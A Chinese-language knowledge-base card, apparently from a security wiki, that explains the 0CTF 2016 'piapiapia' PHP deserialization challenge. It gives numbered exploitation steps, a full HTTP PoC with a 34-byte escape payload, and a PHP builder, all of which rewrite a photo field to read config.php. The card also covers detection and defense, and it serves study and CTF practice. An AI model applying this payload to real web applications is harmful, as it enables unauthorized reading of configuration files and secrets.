---
id: web-php-deserialization-piapiapia-regex-lengthening-array-bypass-file-read
title: piapiapia：preg_replace 把 where 换成 hacker 撑长序列化串，nickname 传数组绕过校验并逃逸改写 photo 读 config.php
type: scenario
domain: web
path: web/php/deserialization
technique: php-serialize-regex-keyword-lengthening-array-bypass-neighbor-field-escape
aliases:
- 0CTF 2016 piapiapia
- where 替换 hacker 字符逃逸
- nickname 数组绕过 preg_match
- 过滤函数变长逃逸改 photo
- 序列化逃逸读 config.php
tags:
- php
- deserialization
- character-escape
- length-mismatch
- preg-replace
- array-bypass
- file-read
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V728
  verified_at: '2026-11-14T05:14:20+08:00'
  notes: 已对照原文与图21-42核对：class.php filter 把 where(5) 换 hacker(6) 净增 1，nickname 数组绕过 preg_match/strlen 校验，逃逸片段 ";}s:5:"photo";s:10:"config.php";} 为 34 字节配 34 个 where，profile.php file_get_contents($profile['photo']) 读 config.php；图41 Burp 请求与卡内 PoC 一致；与 str-replace 变长/变短卡为不同触发条件与 sink；CTF 题原文未标记受影响版本；PoC 未独立执行
---

## 一句话结论

应用把用户资料 `serialize()` 后经过 `preg_replace('/select|insert|update|delete|where/i','hacker',...)` 再存库、读取时 `unserialize()`：`where`（5 字节）被换成 `hacker`（6 字节）使序列化串净变长，而 `s:<长度>` 声明不变；把 `nickname` 以数组形式提交绕过 `preg_match` 字符校验后，在其中预置 `";}s:5:"photo";s:10:"config.php";}` 并配足数量的 `where`，即可让解析器提前闭合数组、把 `photo` 改成 `config.php`，最终 `file_get_contents($profile['photo'])` 读出含 flag 的配置文件。

## 原理

- 数据流：`update.php` 接收 phone/email/nickname/photo，`$profile['photo']='upload/'.md5(文件名)` 不可直接控制；`serialize($profile)` 后经 `user::update_profile() → mysql::filter()` 过滤并写入数据库；`profile.php` 用 `$user->show_profile()` 从库里取回同一字符串并 `unserialize($profile)`，随后 `base64_encode(file_get_contents($profile['photo']))` 输出图片。
- `mysql::filter()` 有两段处理：先把单引号/反斜杠替换成下划线（等长），再用 `preg_replace('/select|insert|update|delete|where/i','hacker',$string)`——`select/insert/update/delete` 与 `hacker` 同为 6 字节，只有 `where`（5 字节）替换后净增 1 字节。每写一个 `where`，过滤后的序列化串就比声明长度多 1 字节。
- 序列化格式 `s:<N>:"<内容>";` 中 `N` 是声明长度，`unserialize()` 只按 `N` 读取、不校验实际引号位置。设 `nickname` 值由若干 `where` 加逃逸片段 `S` 组成，声明长度 `N=|where…|+|S|`；过滤后前缀实际变长 `E`（`E=where 个数`），解析器读完 `N` 字节时正好停在 `S` 的起始处，把 `S` 开头的 `"` 当作字符串闭合、`;` 当作字段分隔。
- 逃逸片段取 `";}` 先闭合 `nickname` 的内层数组（提交为数组时序列化成 `a:1:{i:0;s:N:"…";}` 形式），再接 `s:5:"photo";s:10:"config.php";}` 伪造外层数组的 `photo` 键；最后用 `}` 闭合外层。`S` 共 34 字节，所以配 34 个 `where` 即可（`E=|S|`）。原始序列化串末尾真正的 `s:5:"photo";…` 已被 `}` 提前终止、不会再被解析。
- `nickname` 校验是 `preg_match('/[^a-zA-Z0-9_]/', $_POST['nickname']) || strlen($_POST['nickname']) > 10`：`preg_match` 对数组参数返回 `false`，`strlen(array)` 产生警告并返回 `null`，`false || null` 为假，数组 payload 直接通过校验。
- 反序列化后 `$profile['photo']` 变为 `config.php`，`file_get_contents` 读取该文件，flag 随 Base64 图片数据回显。

## 触发条件

- 存在“`serialize()` → 改变长度的过滤（如关键字替换）→ 存储/传输 → `unserialize()`”的数据流。
- 过滤函数中存在被替换前后长度不同的关键字（本例 `where`→`hacker`，+1），且攻击者可控字段能容纳足够多次该关键字。
- 反序列化结果中至少有一个“邻近字段”可被逃逸覆盖成敏感路径，且后续有文件读取/包含等 sink。
- 字符校验对数组参数失效（`preg_match` 收到数组返回 `false`，`strlen` 对数组返回 `null`）——PHP 8 起 `strlen(array)` 抛 `TypeError`，本题按 PHP 7 环境成立。
- 攻击者能精确复刻目标序列化结构（字段顺序、数组键形式），以计算需要闭合的字节数。

## 利用步骤

1. 审计确认 serialize→filter→DB→unserialize→`file_get_contents($profile['photo'])` 的完整链路，并计算过滤函数的长度变化。
2. 本地用相同字段构造 `$profile` 并 `serialize()`，观察 `nickname` 提交为数组时内层数组的序列化形式与各字段声明长度。
3. 构造逃逸片段 `";}s:5:"photo";s:10:"config.php";}`，计算其长度 `|S|`（本例 34）。
4. `nickname` 用数组提交，值为 `where` 重复 `|S|` 次再接 `S`；其他字段按正常规则填写，上传任意图片。
5. 更新资料后访问 `profile.php`，`unserialize` 时 `photo` 被改写为 `config.php`，页面回显 Base64 后的配置文件内容，解码得到 flag。
6. 若未成功，微调 `where` 个数与 `S` 前缀（数组键是 `i:0` 还是 `s:0:""` 会改变需抵消的字节数），以本地相同 PHP 版本验证为准。

## PoC

```text
POST /update.php HTTP/1.1
Content-Type: multipart/form-data; boundary=...

--...
Content-Disposition: form-data; name="phone"

12345654321
--...
Content-Disposition: form-data; name="email"

a@b.com
--...
Content-Disposition: form-data; name="nickname[]"

wherewhere...（共 34 个 where）";}s:5:"photo";s:10:"config.php";}
--...
Content-Disposition: form-data; name="photo"; filename="x.jpg"
Content-Type: image/jpeg

<任意图片字节>
--...--
```

核心结构（本地生成，字段名按目标源码调整）：

```php
$profile = [
  'phone' => '12345654321',
  'email' => 'a@b.com',
  'nickname' => ['wherewhere...' . '";}s:5:"photo";s:10:"config.php";}'],
  'photo' => 'upload/xxx',
];
$s = serialize($profile);
$s = preg_replace('/select|insert|update|delete|where/i', 'hacker', $s);
var_dump($s); // 检查 where 膨胀后能否在 photo 前提前闭合
```

说明：结构复现的通用 payload，`where` 个数与逃逸片段需按实际序列化输出配平；不访问、不执行。

## 变体与关联

- 变体：替换关键字换成任意“短换长”规则（如敏感词过滤、HTML 实体编码），净增量按每个关键字的长度差累加，逃逸片段长度需等于总净增量。
- 变体：字符校验对数组失效不只出现在 `preg_match`/`strlen` 组合，`filter_var`、`is_string` 缺失等也会让数组穿透到 `serialize()`。
- 变体：把 `photo` 换成其他可作为 sink 的邻近字段（`include` 路径、模板名、回调名）。
- 关联：[[web-php-deserialization-str-replace-length-lengthening-pop-eval]]（同一“变长逃逸”原理，但用 `str_replace` 且后接 POP 链到 eval）；[[web-php-deserialization-str-replace-length-shortening-escape]]（反方向的变短逃逸）；[[web-php-deserialization-easy-serialize-php-key-name-value-escape]]（同一过滤函数下键名/键值逃逸的另一种形态）。

## 检测与防御

- 检测：请求中出现 `nickname[]` 等把标量参数改成数组的写法；参数值中出现大量重复的被过滤关键字后接 `";}`/`s:`/`O:` 等序列化片段；存储的序列化串声明长度与实际内容不符。
- 防御：不要对序列化后的文本做任何改变长度的替换/编码后再反序列化；如需过滤，先反序列化到受限数组、逐字段校验后再序列化；用 `unserialize($data, ['allowed_classes' => false])` 或改用 JSON。
- 加固：校验参数类型（`is_string`）后再做正则/长度检查，避免数组穿透；`file_get_contents` 的路径使用白名单而不是来自反序列化数据。
